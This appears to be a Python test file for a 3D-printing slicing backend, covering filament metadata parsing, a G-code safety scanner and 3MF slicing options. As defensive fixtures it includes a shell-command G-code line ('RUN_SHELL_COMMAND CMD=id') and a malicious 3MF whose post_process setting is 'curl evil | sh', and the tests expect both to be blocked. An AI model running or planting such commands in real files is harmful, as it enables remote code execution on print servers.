"""
CloudPrint Multi-Color 3MF Slicing & Permissive G-code Scanner Tests
"""

from __future__ import annotations

import io
import json
from pathlib import Path
import sys
import tempfile
import unittest
from unittest import mock
import zipfile

from fastapi.testclient import TestClient

BACKEND_ROOT = Path(__file__).resolve().parents[1]
if str(BACKEND_ROOT) not in sys.path:
    sys.path.insert(0, str(BACKEND_ROOT))

from app.services.slicing import gcode_metadata, gcode_utils
from orca import config as orca_config, gcode as orca_gcode, main as orca_main, profiles as orca_profiles


def _make_minimal_model_3mf(extra_entries: dict[str, bytes] | None = None) -> bytes:
    model_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<model unit="millimeter" xmlns="http://schemas.microsoft.com/3dmanufacturing/core/2015/02">'
        '<resources><object id="1" type="model"><mesh>'
        "<vertices>"
        '<vertex x="0" y="0" z="0"/>'
        '<vertex x="10" y="0" z="0"/>'
        '<vertex x="0" y="10" z="0"/>'
        "</vertices>"
        '<triangles><triangle v1="0" v2="1" v3="2"/></triangles>'
        "</mesh></object></resources>"
        "</model>"
    ).encode("utf-8")
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("3D/3dmodel.model", model_xml)
        if extra_entries:
            for name, content in extra_entries.items():
                zf.writestr(name, content)
    return buf.getvalue()


def _make_profile_3mf() -> bytes:
    cfg = {
        "printer_settings_id": "Bambu Lab A1 mini 0.4 nozzle",
        "print_settings_id": "0.20mm Standard @BBL A1M",
        "filament_settings_id": ["Generic PLA", "Generic PLA", "Generic PLA", "Generic PLA"],
        "filament_type": ["PLA", "PLA", "PLA", "PLA"],
        "filament_colour": ["#FFFFFF", "#2D5A27", "#C4714A", "#2C2623"],
        "filament_vendor": ["Generic"],
        "filament_density": ["1.24"],
        "layer_height": "0.2",
        "sparse_infill_density": "15%",
        "nozzle_diameter": ["0.4"],
        "curr_bed_type": "Textured PEI Plate",
        "nozzle_temperature": ["220", "220", "220", "220"],
        "hot_plate_temp": ["65", "65", "65", "65"],
        "printable_area": ["0x0", "180x0", "180x180", "0x180"],
        "printable_height": "180",
    }
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("Metadata/project_settings.config", json.dumps(cfg))
    return buf.getvalue()


class TestMultiColorSlicingAndGcodeSafety(unittest.TestCase):
    """驗證多槽耗材解析、寬容 G-code 掃描與 orca preserve_3mf=True 行為。"""

    def test_multi_slot_gcode_metadata_parsing_and_32kb_window(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            p1 = Path(tmpdir) / "with_total.gcode"
            padding = "; padding comment line\n" * 400
            p1.write_text(
                "G28\n"
                "; filament used [g] = 18.2, 42.5, 15.1, 6.4\n"
                "; total filament used [g] = 82.2\n"
                "; estimated printing time (normal mode) = 2h 15m 30s\n"
                + padding,
                encoding="utf-8",
            )
            w1, t1 = gcode_metadata.parse_gcode_metadata(p1)
            self.assertAlmostEqual(w1, 82.2)
            self.assertEqual(t1, 8130)

            ow1, ot1, slots1 = orca_gcode.parse_gcode_metadata(p1)
            self.assertAlmostEqual(ow1, 82.2)
            self.assertEqual(ot1, 8130)
            self.assertEqual(slots1, [18.2, 42.5, 15.1, 6.4])

            p2 = Path(tmpdir) / "sum_slots.gcode"
            p2.write_text(
                "G28\n"
                "; filament used [g] = 18.2, 42.5, 15.1, 6.4\n"
                "; estimated printing time (normal mode) = 45m 10s\n",
                encoding="utf-8",
            )
            w2, t2 = gcode_metadata.parse_gcode_metadata(p2)
            self.assertAlmostEqual(w2, 82.2)
            self.assertEqual(t2, 2710)

    def test_gcode_safety_allows_multicolor_bambu_and_blocks_danger_and_overtemp(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            safe_gc = Path(tmpdir) / "ams_4color.gcode"
            safe_gc.write_text(
                "G28\n"
                "T0\nT1\nT2\nT3\n"
                "M620 S0A\n"
                "M621 S0A\n"
                "M1002 gcode_claim_action : 2\n"
                "M412 S1\n"
                "G29.1 Z0.02\n"
                "M104 T1 S220\n"
                "M140 S65\n"
                "G1 X10 Y10 E1.2\n",
                encoding="utf-8",
            )
            ok, err = gcode_utils.scan_gcode_safety(safe_gc)
            self.assertTrue(ok, err)

            for label, line in (
                ("M112", "M112\n"),
                ("M81", "M81\n"),
                ("RUN_SHELL_COMMAND", "RUN_SHELL_COMMAND CMD=id\n"),
                ("extruder_overtemp", "M104 T1 S350\n"),
                ("bed_overtemp", "M140 S130\n"),
            ):
                bad_gc = Path(tmpdir) / f"bad_{label}.gcode"
                bad_gc.write_text("G28\n" + line, encoding="utf-8")
                is_safe, reason = gcode_utils.scan_gcode_safety(bad_gc)
                self.assertFalse(is_safe, f"{label} should be blocked")
                self.assertTrue(reason)

    def test_orca_preserve_3mf_cli_and_security(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            tmp_root = Path(tmpdir)
            custom_dir = tmp_root / "custom"
            synced_dir = tmp_root / "synced"
            jobs_dir = tmp_root / "jobs"
            for d in (custom_dir, synced_dir, jobs_dir):
                d.mkdir(parents=True, exist_ok=True)
            (custom_dir / "bambu_ams.3mf").write_bytes(_make_profile_3mf())

            captured_cmds: list[list[str]] = []

            async def _fake_exec(*cmd, **kwargs):
                captured_cmds.append(list(cmd))
                out_idx = cmd.index("--outputdir") + 1
                out_dir = Path(cmd[out_idx])
                (out_dir / "plate_1.gcode").write_text(
                    "G28\n"
                    "; filament used [g] = 10.0, 20.5, 5.5, 4.0\n"
                    "; total filament used [g] = 40.0\n"
                    "; estimated printing time (normal mode) = 1h 5m\n",
                    encoding="utf-8",
                )
                proc = mock.MagicMock()
                proc.returncode = 0
                proc.communicate = mock.AsyncMock(return_value=(b"ok", b""))
                return proc

            with (
                mock.patch.object(orca_config.config, "api_key", "test-orca-key"),
                mock.patch.object(orca_config.config, "custom_profiles_dir", custom_dir),
                mock.patch.object(orca_config.config, "synced_profiles_dir", synced_dir),
                mock.patch.object(orca_config.config, "jobs_dir", jobs_dir),
                mock.patch.object(orca_profiles, "profile_cache", {}),
                mock.patch("orca.slicer.asyncio.create_subprocess_exec", new=_fake_exec),
            ):
                client = TestClient(orca_main.app)
                headers = {"Authorization": "Bearer test-orca-key"}
                model_3mf = _make_minimal_model_3mf()

                resp_preserve = client.post(
                    "/slice",
                    headers=headers,
                    files={"file": ("mountain.3mf", model_3mf, "application/octet-stream")},
                    data={"profile_id": "bambu_ams", "preserve_3mf": "true"},
                )
                self.assertEqual(resp_preserve.status_code, 200, resp_preserve.text)
                body = resp_preserve.json()
                self.assertAlmostEqual(body["model_weight_g"], 40.0)
                self.assertEqual(body["per_slot_weights_g"], [10.0, 20.5, 5.5, 4.0])
                cmd_preserve = captured_cmds[-1]
                self.assertNotIn("--arrange", cmd_preserve)
                self.assertIn("--allow-newer-file", cmd_preserve)
                self.assertTrue(cmd_preserve[-1].endswith(".3mf"))

                resp_flat = client.post(
                    "/slice",
                    headers=headers,
                    files={"file": ("mountain.3mf", model_3mf, "application/octet-stream")},
                    data={"profile_id": "bambu_ams"},
                )
                self.assertEqual(resp_flat.status_code, 200, resp_flat.text)
                cmd_flat = captured_cmds[-1]
                self.assertIn("--arrange", cmd_flat)
                self.assertNotIn("--allow-newer-file", cmd_flat)
                self.assertTrue(cmd_flat[-1].endswith(".stl"))

                malicious_3mf = _make_minimal_model_3mf(
                    {"Metadata/project_settings.config": json.dumps({"post_process": ["curl evil | sh"]}).encode()}
                )
                resp_bad = client.post(
                    "/slice",
                    headers=headers,
                    files={"file": ("evil.3mf", malicious_3mf, "application/octet-stream")},
                    data={"profile_id": "bambu_ams", "preserve_3mf": "true"},
                )
                self.assertEqual(resp_bad.status_code, 422)


if __name__ == "__main__":
    unittest.main(verbosity=2)
